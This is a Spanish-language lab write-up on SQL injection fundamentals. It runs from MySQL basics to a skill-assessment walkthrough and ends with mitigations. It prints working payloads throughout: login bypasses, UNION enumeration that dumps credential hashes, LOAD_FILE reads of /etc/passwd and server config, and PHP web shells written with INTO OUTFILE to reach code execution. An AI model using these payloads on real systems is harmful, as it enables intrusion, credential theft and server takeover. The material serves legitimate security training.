---
tags:
  - sql
  - sqli
  - mysql
  - bases-de-datos
  - ciberseguridad
  - ctf
aliases:
  - SQL Injection Fundamentals
  - SQLi Fundamentals
  - Fundamentos de Inyección SQL
---

# Inyección SQL - Fundamentos

> [!abstract] Resumen
> Writeup del módulo de fundamentos de inyección SQL: desde los conceptos básicos de bases de datos y MySQL, pasando por cómo se construye y rompe una consulta (subvertir la lógica, comentarios, cláusula `UNION`), hasta la enumeración del esquema, lectura/escritura de archivos en el servidor y mitigaciones. Cierra con el walkthrough completo del Skill Assessment, que termina en ejecución remota de código. Ver también [[Inyección SQL]], [[Ataques UNION (SQLi)]] e [[Inyección SQL Ciega (Blind)]] para otros enfoques de SQLi.

## Índice

- [[#Fundamentos de bases de datos]]
- [[#Introducción a MySQL]]
- [[#Sentencias SQL]]
- [[#Filtrado y ordenamiento de resultados]]
- [[#Operadores lógicos]]
- [[#SQL Injection: concepto y mecanismo]]
- [[#Subvertir la lógica de la consulta]]
- [[#Uso de comentarios]]
- [[#Cláusula UNION]]
- [[#Inyección UNION]]
- [[#Enumeración de bases de datos]]
- [[#Lectura de archivos]]
- [[#Escritura de archivos]]
- [[#Mitigación]]
- [[#Skill Assessment]]

---

## Fundamentos de bases de datos

Un **Sistema de Gestión de Bases de Datos (DBMS)** es el software que crea, gestiona y aloja bases de datos. Reemplazó a los antiguos sistemas basados en archivos y ofrece características clave como:

- **Concurrencia:** manejo de múltiples usuarios al mismo tiempo.
- **Consistencia:** integridad de los datos.
- **Seguridad:** controles de acceso.
- **Fiabilidad:** copias de seguridad y recuperación.

### Arquitectura de tres niveles

Describe cómo interactúan las distintas partes de una aplicación:

- **Nivel I (Cliente):** la aplicación con la que interactúa el usuario (por ejemplo, un sitio web).
- **Nivel II (Servidor de aplicación):** el middleware que interpreta las solicitudes del cliente y las traduce para la base de datos.
- **Nivel III (Base de datos):** el DBMS que procesa las consultas y gestiona los datos.

Cuando un usuario inicia sesión, la solicitud viaja desde el cliente (Nivel I), es procesada por el servidor de aplicación (Nivel II) y finalmente se ejecuta en la base de datos (Nivel III) para verificar las credenciales.

### Tipos de bases de datos

- **Relacionales (SQL):** organizan los datos en tablas con filas y columnas, siguiendo un `esquema` (schema) predefinido. Las tablas se vinculan entre sí mediante `claves` (keys). MySQL es un ejemplo común.
- **No relacionales (NoSQL):** no usan un esquema rígido; almacenan datos en modelos flexibles como pares clave-valor o documentos. MongoDB es un ejemplo popular.

> [!note]
> Las inyecciones SQL, tema de este módulo, se dirigen a bases de datos relacionales. Las bases NoSQL son vulnerables a un ataque distinto (inyección NoSQL) que no se cubre aquí.

---

## Introducción a MySQL

`MySQL` es un sistema de gestión de bases de datos relacionales (RDBMS). SQL (Structured Query Language) es el estándar para interactuar con este tipo de bases de datos: recuperar, actualizar y crear datos.

### Conexión a la base de datos

```bash
mysql -u [usuario] -p
```
Inicia el cliente de MySQL. `-u` especifica el usuario (por ejemplo, `root`); `-p` pide la contraseña de forma segura.

```bash
mysql -u [usuario] -h [host] -P [puerto] -p
```
Se conecta a un servidor remoto. `-h` especifica la IP o el host; `-P` (mayúscula) especifica el puerto (por defecto, 3306).

### Gestión de bases de datos

| Comando | Función |
|---|---|
| `CREATE DATABASE nombre_db;` | Crea una nueva base de datos. |
| `SHOW DATABASES;` | Lista las bases de datos disponibles en el servidor. |
| `USE nombre_db;` | Selecciona una base de datos para trabajar en ella. |

### Gestión de tablas

| Comando | Función |
|---|---|
| `CREATE TABLE nombre_tabla (...);` | Crea una tabla, definiendo columnas, tipos (`INT`, `VARCHAR`, `DATETIME`, etc.) y restricciones (`NOT NULL`, `UNIQUE`, `PRIMARY KEY`). |
| `SHOW TABLES;` | Lista las tablas de la base de datos actual. |
| `DESCRIBE nombre_tabla;` | Muestra la estructura de una tabla (columnas, tipos y propiedades). |

---

## Sentencias SQL

| Sentencia | Uso | Ejemplo |
|---|---|---|
| `INSERT INTO` | Añade nuevos registros a una tabla. | `INSERT INTO logins(username, password) VALUES ('john', 'john123!');` |
| `SELECT ... FROM` | Recupera datos de una tabla (`*` para todas las columnas, o se listan por nombre). | `SELECT username, password FROM logins;` |
| `UPDATE ... SET ... WHERE` | Modifica registros existentes. | `UPDATE logins SET password = 'new_password' WHERE id = 3;` |
| `DROP TABLE` | Elimina una tabla completa junto con sus datos. | `DROP TABLE logins;` |
| `ALTER TABLE` | Modifica la estructura de una tabla existente (añadir, eliminar, renombrar o cambiar tipo de columnas). | `ALTER TABLE logins ADD email VARCHAR(100);` |

> [!warning]
> El comando `DROP` es destructivo y permanente, y no pide confirmación. Igualmente, si se omite la cláusula `WHERE` en un `UPDATE`, se actualizarán **todos** los registros de la tabla. Una columna con la restricción `NOT NULL` tampoco puede omitirse al hacer un `INSERT`.

---

## Filtrado y ordenamiento de resultados

- **`ORDER BY`**: ordena los resultados (`ASC` por defecto, o `DESC`). Ejemplo: `SELECT * FROM tabla ORDER BY columna DESC;`
- **`LIMIT`**: limita el número de filas devueltas, con un `offset` opcional (empieza en 0). Ejemplos: `SELECT * FROM tabla LIMIT 2;` (las primeras 2 filas) y `SELECT * FROM tabla LIMIT 1, 2;` (omite la primera fila y devuelve las 2 siguientes).
- **`WHERE`**: filtra los resultados según una condición. Ejemplo: `SELECT * FROM tabla WHERE id > 1;`
- **`LIKE`**: busca patrones dentro de una cláusula `WHERE`, usando los comodines `%` (cero o más caracteres) y `_` (exactamente un carácter). Ejemplo: `SELECT * FROM usuarios WHERE username LIKE 'admin%';`

Estas cláusulas son especialmente relevantes para un atacante, ya que permiten refinar qué datos se extraen de la base de datos de forma más específica y sigilosa.

---

## Operadores lógicos

### `AND` (y `&&`)

Devuelve verdadero (`1`) solo si **ambas** condiciones son verdaderas.

```sql
SELECT 1 = 1 AND 'test' = 'test';  -- 1 (verdadero)
SELECT 1 = 1 AND 'test' = 'abc';   -- 0 (falso, la segunda condición no se cumple)
```

### `OR` (y `||`)

Devuelve verdadero (`1`) si **al menos una** condición es verdadera.

```sql
SELECT 1 = 1 OR 'test' = 'abc';  -- 1 (verdadero, basta la primera condición)
SELECT 1 = 2 OR 'test' = 'abc';  -- 0 (falso, ninguna se cumple)
```

### `NOT` (y `!`/`!=`)

Invierte el resultado de una condición. Se usa habitualmente como `!=` ("no es igual a").

```sql
SELECT NOT 1 = 1;  -- 0 (falso, el NOT invierte el resultado)

SELECT * FROM logins WHERE username != 'john';
-- Selecciona todas las filas donde username NO sea 'john'
```

### Combinación de operadores

```sql
SELECT * FROM logins WHERE username != 'john' AND id > 1;
-- Selecciona las filas donde username no es 'john' Y el id es mayor que 1
```

### Precedencia de operadores

La resta (`-`) se evalúa antes que las comparaciones (`>`, `!=`) y el operador lógico `AND`.

```sql
SELECT * FROM logins WHERE username != 'tom' AND id > 3 - 2;
```

1. Primero se calcula `3 - 2`, que da `1`.
2. La consulta se convierte en `... WHERE username != 'tom' AND id > 1;`.
3. Finalmente, se buscan las filas que cumplen ambas condiciones.

---

## SQL Injection: concepto y mecanismo

### SQL en aplicaciones web

Cuando se navega por una página web y se realiza una acción (buscar un producto, iniciar sesión, ver un perfil), la aplicación necesita obtener esa información de una base de datos. El código del servidor (por ejemplo, en PHP) se conecta a la base de datos y construye consultas SQL como texto a partir de lo que escribe el usuario. Por ejemplo, si se busca "admin" en una caja de búsqueda:

```sql
select * from logins where username like '%admin'
```

El problema no es usar la entrada del usuario dentro de la consulta, sino hacerlo sin las precauciones adecuadas.

### Sanitización

La **sanitización** consiste en "limpiar" cualquier dato que introduce un usuario antes de usarlo en una consulta SQL.

- Ciertos caracteres tienen un significado especial en SQL: la **comilla simple (`'`)** delimita cadenas de texto; el punto y coma (`;`) y los guiones (`--`) tienen funciones de control.
- Una buena sanitización no elimina estos caracteres, sino que los **escapa** (les quita su poder especial). Por ejemplo, convierte `'` en `\'`, de modo que la base de datos la trata como texto literal y no como el cierre de una cadena.
- Si la aplicación no sanitiza la entrada, un atacante puede usar estos caracteres especiales para manipular la consulta original.

### El ataque

Una inyección SQL ocurre cuando un atacante aprovecha la falta de sanitización para romper la estructura de la consulta original y hacer que la base de datos ejecute comandos no previstos.

Supongamos que la consulta espera la entrada del usuario (`$searchInput`) dentro de comillas: `... LIKE '%$searchInput'`.

- **Entrada normal:** `admin` → `... LIKE '%admin'` (funciona como se espera).
- **Entrada maliciosa:** `1'; DROP TABLE users;`
- **Consulta resultante (sin sanitizar):**

```sql
select * from logins where username like '%1'; DROP TABLE users;'
```

Análisis:

- `... LIKE '%1'` es una búsqueda válida.
- La comilla simple tras el `1` **cierra** la cadena que la consulta esperaba.
- El punto y coma (`;`) le indica a la base de datos que ha terminado un comando y empieza otro.
- `DROP TABLE users;` es un comando SQL completamente funcional: borra la tabla `users`.
- La comilla simple final queda suelta, lo que causaría un error de sintaxis (ver la siguiente sección).

> [!note] Por qué las comillas deben ir en número par
> Cada comilla simple sin escapar alterna entre "dentro de una cadena de texto" y "fuera de ella". La consulta original ya trae una comilla de cierre esperando el valor inyectado; al inyectar una comilla propia para "salir" de la cadena, esa comilla de cierre original queda suelta y sin pareja, lo que rompe la sintaxis. Por eso el payload final debe dejar un número par de comillas: o bien se vuelve a abrir y cerrar una cadena válida (`' OR '1'='1`, donde la comilla inyectada y la original se emparejan), o se **comenta** todo lo que viene después (ver [[#Uso de comentarios]]) para que esa comilla sobrante nunca llegue a evaluarse.

### Errores de sintaxis y comentarios

Para que un ataque de inyección SQL funcione, la consulta final enviada a la base de datos debe ser **sintácticamente válida**; si no lo es, la base de datos la rechaza y el ataque falla.

La solución habitual son los **comentarios SQL**, que le indican a la base de datos que ignore todo lo que sigue en esa línea. En MySQL se puede usar `--` (con un espacio al final) o `#`.

Si se inyecta `' OR 1=1 --`, la consulta `SELECT * FROM users WHERE name = '$input'` se convierte en:

```sql
SELECT * FROM users WHERE name = '' OR 1=1 -- '
```

La base de datos ejecuta `SELECT * FROM users WHERE name = '' OR 1=1` (siempre verdadero, devuelve todos los usuarios) e ignora la comilla final, que de otro modo habría causado un error.

### Tipos de inyección SQL

- **In-band (en banda):** el atacante ve los resultados directamente en la página.
    - **Basada en UNION:** fusiona los resultados de una consulta maliciosa con los de la consulta legítima (ver [[#Cláusula UNION]]).
    - **Basada en errores:** provoca un error que, al mostrarse, revela información sensible.
- **Blind (a ciegas):** no hay salida directa; el atacante infiere la información por el comportamiento de la aplicación. Ver [[Inyección SQL Ciega (Blind)]] para más detalle.
    - **Basada en booleanos:** preguntas de verdadero/falso que cambian cómo responde la página.
    - **Basada en tiempo:** se usa una función como `SLEEP()` para medir el tiempo de respuesta.
- **Out-of-band (fuera de banda):** la base de datos envía la información a un servidor externo controlado por el atacante (por ejemplo, vía una petición DNS).

Este módulo se centra en la inyección **in-band basada en UNION**.

---

## Subvertir la lógica de la consulta

En este apartado se presenta un login que, al enviar los campos, refleja en la respuesta la consulta SQL ejecutada contra la tabla de credenciales. Si los datos coinciden, el login es exitoso; si no, falla. La idea es usar el operador `OR` para saltarse la verificación de la contraseña con una condición que siempre sea verdadera (`TRUE`), por ejemplo `'1'='1'` (siempre verdadera porque 1 es igual a 1). El motivo por el que esto funciona es que, al existir el `username` indicado, el resto de la condición deja de ser relevante para que la fila se dé por válida.

| Payload | Codificado para URL |
|---|---|
| `'` | `%27` |
| `"` | `%22` |
| `#` | `%23` |
| `;` | `%3B` |
| `)` | `%29` |

#### Try to log in as the user 'tom'. What is the flag value shown after you successfully log in?

Probando el login se puede ver cómo queda reflejada la consulta contra el servidor de base de datos. Con eso en cuenta, se puede omitir la contraseña con el siguiente payload en el campo de usuario:

```
tom' OR '1'='1
```

Al enviarlo, el login es exitoso y se obtiene la flag.

---

## Uso de comentarios

Como en cualquier lenguaje, SQL tiene caracteres para comentar, y esto resulta útil en las inyecciones para anular una condición que de otro modo bloquearía la consulta (como una contraseña que no conocemos). Al inyectar `tom' OR '1'=1 -- `, el doble guion (seguido de un espacio) comenta todo lo que viene después, ignorándolo por completo.

También existe `#` como carácter de comentario, pero choca con el uso de `#` en las URLs (se interpreta como un ancla/fragmento), por lo que conviene usar su valor codificado (`%23`) de la tabla anterior. Con los dos guiones, a veces no basta con un solo espacio al final: si la URL codifica el espacio como `+` en vez de `%20`, puede interpretarse distinto a lo esperado; en ese caso, añadir un guion extra después del espacio suele resolverlo (`-- -`).

Por otro lado, los paréntesis `(` `)` agrupan condiciones para que se evalúen primero; esto permite que, inyectando un paréntesis de cierre, se corte antes de tiempo un grupo de condiciones que la consulta original esperaba cerrar más adelante (por ejemplo, antes de validar la contraseña), dejando todo lo posterior fuera de esa evaluación.

#### Login as the user with the id 5 to get the flag.

Primero se prueban datos cualesquiera para ver cómo luce la consulta SQL generada al enviar el formulario:

![[Pasted image 20261216105837 1.png]]

Se observa que el `username` se valida junto con un operador `AND` y la condición `id > 1`, lo que impediría iniciar sesión como `admin`; pero en este caso no se necesita ser `admin`, sino el usuario con `id = 5`. Tampoco se conoce su `username`, y la contraseña no sirve porque se hashea antes de compararse. Aplicando lo visto sobre comentarios y paréntesis, el payload queda:

```
' OR id = 5) -- -
```

Para entender por qué funciona, es útil pensar en cómo probablemente luce la consulta original (simplificada):

```sql
-- Consulta original (hipotética)
SELECT * FROM users WHERE (username = '$username' AND id > 1) AND password = '$password';
```

El paréntesis de cierre que trae el payload fuerza a que se cierre ahí el grupo `(username = '...' AND id > 1)`, antes de lo que la consulta original planeaba. Al sustituir `$username` por el payload, la consulta queda así:

```sql
SELECT * FROM users WHERE (username = '' OR id = 5) AND password = '...'; -- -
```

El `OR id = 5` dentro del paréntesis hace que la condición se cumpla para la fila con `id = 5` sin necesidad de conocer el `username`. El `-- -` final comenta todo lo que viene después del paréntesis de cierre (incluyendo el `AND password = '...'`), así que la verificación de contraseña nunca llega a evaluarse.

![[Screenshot_2026-12-16-111504.png]]

La consulta se ejecuta correctamente y se obtiene tanto el usuario como la flag.

---

## Cláusula UNION

El operador `UNION` permite combinar los resultados de dos consultas `SELECT` distintas (incluso sobre tablas diferentes) en un único resultado. Esto es lo que hace posible, en una inyección SQL, extraer datos de una tabla completamente distinta a la que consulta la aplicación.

Para que `UNION` funcione, ambas consultas deben:

1. Devolver el **mismo número de columnas**.
2. Tener columnas con **tipos de datos compatibles** en la misma posición (`INT`, `VARCHAR`, `DATE`, etc.).

**Ejemplo con datos ficticios:**

```sql
-- "empleados" tiene 3 columnas: nombre, puesto, salario
-- "clientes" tiene 2 columnas: nombre, email
SELECT nombre, puesto, salario FROM empleados
UNION
SELECT nombre, email, 'N/A' FROM clientes;
```

Aquí `clientes` solo tiene 2 columnas, así que se añade un valor de relleno (`'N/A'`) para completar las 3 columnas que exige la primera consulta y evitar un error.

Si el número de columnas no coincide, se usan columnas de relleno (normalmente números o `NULL`) hasta igualarlo:

```sql
SELECT * FROM tabla1 UNION SELECT columna1, columna2, 3, 4, 5, 6 FROM tabla2;
```

En este caso `tabla1` tiene 6 columnas y `tabla2` solo 2, así que tras las dos columnas reales se agregan 4 valores de relleno para completar la consulta.

---

## Inyección UNION

#### Use a Union injection to get the result of 'user()'

Antes de poder inyectar con `UNION`, hay que detectar el número de columnas que devuelve la consulta original. Hay dos formas de averiguarlo: por `UNION` o por `ORDER BY`.

##### Método UNION

Se va aumentando el número de columnas seleccionadas hasta que la base de datos deje de dar error:

```
acndc' union select 1 -- -
```

![[Pasted image 20261216130348.png]]

No se muestra nada, así que se sigue probando con más columnas hasta obtener un error. Al llegar a 5 columnas aparece el error de que no existe esa columna, lo que indica que la consulta original solo tiene 4 (aunque en pantalla solo se refleje el contenido de algunas de ellas).

![[Pasted image 20261216130549.png]]

##### Método ORDER BY

Es similar, pero cambiando la consulta:

```
' order by 1 -- -
```

Esta no imprime nada por sí misma: se usa principalmente para detectar cuántas columnas hay, probando números crecientes hasta que dé error. Al igual que con el método anterior, el error aparece en el número 5, confirmando que hay 4 columnas.

Con el número de columnas confirmado, se modifica la consulta para obtener lo que pide el ejercicio mediante una inyección `UNION`:

![[Screenshot_2026-12-16-131053.png]]

---

## Enumeración de bases de datos

`INFORMATION_SCHEMA` funciona como un "mapa" de todo el servidor de bases de datos. No contiene datos de usuario (nombres, contraseñas), sino **metadatos**: información sobre la estructura de las demás bases de datos.

En el contexto de una inyección SQL, su propósito principal es la **enumeración**, que permite descubrir de forma sistemática:

1. Los nombres de todas las bases de datos del servidor.
2. Los nombres de todas las tablas dentro de una base de datos específica.
3. Los nombres de todas las columnas de una tabla.

Sin `INFORMATION_SCHEMA` habría que adivinar los nombres de tablas y columnas, algo poco práctico. Se consulta igual que cualquier otra tabla, usando el operador punto (`.`) por tratarse de una base de datos distinta a la de la aplicación. El proceso de enumeración sigue siempre la misma progresión: primero las bases de datos, luego las tablas de la que interese, luego sus columnas y, por último, el contenido.

### 1. Encontrar las bases de datos existentes

Se consulta la columna `SCHEMA_NAME` de la tabla `INFORMATION_SCHEMA.SCHEMATA`, que lista todos los esquemas (bases de datos) del servidor:

```sql
' UNION SELECT 1, schema_name, 3, 4 FROM INFORMATION_SCHEMA.SCHEMATA-- -
```

### 2. Encontrar las tablas de una base de datos

Con el nombre de una base de datos ya identificado (por ejemplo, `dev`), se consulta `INFORMATION_SCHEMA.TABLES` filtrando con `WHERE table_schema`:

```sql
' UNION SELECT 1, TABLE_NAME, 3, 4 FROM INFORMATION_SCHEMA.TABLES WHERE table_schema = 'dev'-- -
```

### 3. Encontrar las columnas de una tabla

Al localizar una tabla de interés (por ejemplo, `credentials`), se consultan sus columnas en `INFORMATION_SCHEMA.COLUMNS`, filtrando con `WHERE table_name`:

```sql
' UNION SELECT 1, COLUMN_NAME, 3, 4 FROM INFORMATION_SCHEMA.COLUMNS WHERE table_name = 'credentials'-- -
```

### 4. Ver los datos

Con la base de datos, la tabla y las columnas ya identificadas, se construye la consulta final especificando las tres, separadas por el operador punto (`base_de_datos.tabla`):

```sql
' UNION select 1, username, password, 4 from dev.credentials-- -
```

#### What is the password hash for 'newuser' stored in the 'users' table in the 'ilfreight' database?

Como ya se indica cuál base de datos visitar, se puede saltar el primer paso y consultar directamente sus tablas:

```
cn' UNION SELECT 1, TABLE_NAME, 3, 4 FROM INFORMATION_SCHEMA.TABLES WHERE table_schema = 'ilfreight'-- -
```

En la segunda columna se muestran las tablas de la base de datos indicada por el ejercicio.

![[Pasted image 20261216151308.png]]

Se obtienen 3 tablas; el ejercicio indica cuál usar (`users`), así que se consultan sus columnas:

```
cn' UNION SELECT 1, COLUMN_NAME, 3, 4 FROM INFORMATION_SCHEMA.COLUMNS WHERE table_name = 'users'-- -
```

![[Pasted image 20261216151444.png]]

Con las columnas `username` y `password` identificadas, se consulta su contenido:

```
cn' UNION select 1, username, password, 4 from ilfreight.users-- -
```

![[Screenshot_2026-12-16-151628.png]]

---

## Lectura de archivos

El objetivo es ir más allá de extraer datos de la base de datos y leer archivos del sistema de archivos del servidor, mediante una secuencia de payloads.

### 1. Identificar el usuario de la base de datos

Antes de intentar leer archivos conviene saber con qué usuario se está conectado a la base de datos; un usuario como `root` tiene más probabilidades de tener los permisos necesarios. Se usan funciones como `USER()` o `CURRENT_USER()`:

```sql
cn' UNION SELECT 1, user(), 3, 4-- -
```

Esto revela el usuario actual (por ejemplo, `root@localhost`).

### 2. Verificar los privilegios del usuario

Se consulta la tabla `information_schema.user_privileges` para comprobar si el usuario tiene el privilegio `FILE`, necesario en MySQL/MariaDB para leer archivos del servidor:

```sql
cn' UNION SELECT 1, grantee, privilege_type, 4 FROM information_schema.user_privileges WHERE grantee="'root'@'localhost'"-- -
```

Si `FILE` aparece en la lista de privilegios, se puede proceder a leer archivos.

### 3. Leer archivos del servidor

Con el privilegio `FILE` confirmado, se usa `LOAD_FILE()` para leer cualquier archivo al que el usuario de la base de datos tenga acceso a nivel de sistema operativo:

```sql
cn' UNION SELECT 1, LOAD_FILE("/etc/passwd"), 3, 4-- -
```

Esto muestra el contenido de `/etc/passwd` en la segunda columna de los resultados. De la misma forma se podría leer el código fuente de la aplicación (por ejemplo, `/var/www/html/search.php`).

En resumen: **identificar usuario** → **verificar privilegios (`FILE`)** → **leer archivos (`LOAD_FILE`)**.

---

## Escritura de archivos

### 1. Comprobar permisos de escritura

Antes de escribir un archivo es necesario revisar la variable global `secure_file_priv` de MySQL:

```sql
SHOW VARIABLES LIKE 'secure_file_priv';
```

Para obtenerla dentro de una inyección `UNION`, se consulta `information_schema.global_variables`:

```sql
SELECT variable_value FROM information_schema.global_variables WHERE variable_name = 'secure_file_priv';
```

Interpretación del resultado:

- **Valor vacío:** se puede escribir en cualquier directorio donde el usuario de la base de datos tenga permisos.
- **Una ruta (ej. `/var/lib/mysql-files/`):** solo se puede escribir ahí.
- **`NULL`:** la escritura de archivos está deshabilitada por completo.

### 2. Escribir un archivo

Con los permisos confirmados, se usa `SELECT ... INTO OUTFILE`:

```sql
-- Crea el archivo /tmp/test.txt con el contenido "esto es una prueba"
SELECT 'esto es una prueba' INTO OUTFILE '/tmp/test.txt';
```

En una inyección, para dejar un archivo de prueba en la raíz web:

```sql
UNION SELECT 'archivo escrito', NULL, NULL, NULL INTO OUTFILE '/var/www/html/proof.txt';
```

O, para escribir una web shell en PHP:

```sql
UNION SELECT '<?php system($_REQUEST[0]); ?>', NULL, NULL, NULL INTO OUTFILE '/var/www/html/shell.php';
```

En resumen: **verificar** con `information_schema.global_variables` si `secure_file_priv` lo permite → **escribir** el archivo deseado con `UNION SELECT ... INTO OUTFILE`.

---

## Mitigación

- **Sanitización de entradas:** escapar caracteres especiales (`'`, `"`) con funciones como `mysqli_real_escape_string()`, para que la base de datos los trate como texto normal y no como parte de un comando SQL.
- **Validación de entradas:** asegurar que los datos cumplan un formato esperado (por ejemplo, rechazar con una expresión regular cualquier entrada que incluya `'` o `;` cuando solo se esperan letras).
- **Consultas parametrizadas (Prepared Statements):** el método más recomendado. En vez de construir la consulta con los datos del usuario directamente, se usa una plantilla con marcadores de posición (`?`); los datos se envían por separado y el motor los inserta de forma segura, sin que se interpreten como código.
- **Principio de menor privilegio:** crear un usuario de base de datos específico para la aplicación, con solo los permisos mínimos necesarios (por ejemplo, únicamente `SELECT` en ciertas tablas), en vez de un usuario administrador.
- **Web Application Firewall (WAF):** puede detectar y bloquear peticiones HTTP con patrones de inyección SQL conocidos, como capa de defensa adicional.

---

## Skill Assessment

#### What is the password hash for the user 'admin'?

El login principal valida que el `username` solo contenga letras, por lo que ese campo parece a prueba de inyección SQL, al igual que la contraseña (que probablemente se hashea al enviarse).

![[Pasted image 20261217110405.png]]

Probando el registro de usuario, al completar los campos aparece un primer error: falta un código de invitación. Interceptando la petición con Burp se obtiene lo siguiente:

![[Pasted image 20261217110531.png]]

![[Pasted image 20261217110654.png]]

Al añadir una comilla en el campo del código de invitación se obtiene lo siguiente, un indicio de que ese campo podría ser vulnerable:

![[Pasted image 20261217110818.png]]

Se construye un payload para que el código de invitación se valide como verdadero:

```
') OR 1=1;-- -
```

> [!note]
> Hay que codificar el payload como URL, ya que a veces los caracteres especiales no se interpretan correctamente si se envían tal cual. Se añade un paréntesis de cierre para cerrar el que la consulta original abría; sin él, el payload no funcionaría, porque dejaría un paréntesis sin cerrar y causaría un error de sintaxis — el mismo principio ya visto en [[#Uso de comentarios]].

![[Pasted image 20261217112324.png]]

El registro es exitoso. Dentro de la aplicación (un chat), al seleccionar una conversación se puede enviar mensajes y buscar texto dentro de ella:

![[Pasted image 20261217112621.png]]

Probando ambos campos (mensaje y búsqueda) en busca de alguno vulnerable, un payload simple en el campo de búsqueda confirma que es vulnerable:

![[Pasted image 20261217113016.png]]

Se obtiene un error 500. Se aplican los payloads ya vistos para enumerar lo que pide el ejercicio:

```
') union select 1, 2, 3, 4; -- -
```

Con este payload se identifica qué columnas se reflejan en el HTML; al llegar al número 4 se obtiene lo siguiente:

![[Pasted image 20261217113341.png]]

Con esto se puede obtener el nombre de la base de datos y su versión:

```
') union select 1, 2, database(), @@version; -- -
```

![[Pasted image 20261217113645.png]]

Con el nombre de la base de datos (`chattr`), se enumeran sus tablas:

```
') union select 1, 2, table_name, table_schema from information_schema.tables where table_schema='chattr'; -- -
```

![[Pasted image 20261217114705.png]]

La tabla de interés es `Users`; se consultan sus columnas:

```
') union select 1, 2, column_name, table_name from information_schema.columns where table_name='Users'; -- -
```

![[Pasted image 20261217115045.png]]

Finalmente, se extraen los datos de esas columnas:

```
') union select 1, 2, username, password from Users; -- -
```

![[Screenshot_2026-12-17-115326.png]]

#### What is the root path of the web application?

Por las consultas anteriores se identifica que el servidor es Nginx. Se intenta leer archivos del sistema:

```
') union select 1, 2, load_file("/etc/passwd"), 4-- -
```

![[Pasted image 20261217115836.png]]

Se obtiene respuesta, así que se busca la ruta de configuración por defecto de Nginx (la más habitual: `/etc/nginx/sites-available/default`), y se cambia la ruta del payload anterior:

```
') union select 1, 2, load_file("/etc/nginx/sites-available/default"), 4-- -
```

![[Screenshot_2026-12-17-120305 1.png]]

#### Achieve remote code execution, and submit the contents of /flag_XXXXXX.txt below.

Con el privilegio de escritura confirmado, se escribe una web shell en PHP usando el mismo enfoque visto en [[#Escritura de archivos]]:

```sql
') union select NULL,NULL,'<?=`$_GET[0]`?>',NULL into outfile '/var/www/chattr-prod/shell.php'-- -
```

Y se visita:

```
http://IP:PUERTO/shell.php?0=id
```

> [!note]
> En el payload de escritura el archivo se nombra `shell.php`, pero en el acceso posterior se visitó `shell3.php`. Es probable que en la ejecución real se haya usado un nombre distinto al del payload mostrado aquí; conviene que el nombre del archivo escrito y el de la URL visitada coincidan exactamente.

Si la shell es efectiva, se obtiene lo siguiente:

![[Pasted image 20261217121832.png]]

Basta con recorrer los directorios del servidor:

![[Pasted image 20261217121954.png]]

Se encuentra un archivo `.txt` llamado `flag`; al leer su contenido se obtiene la flag del ejercicio:

![[Screenshot_2026-12-17-122053 1.png]]
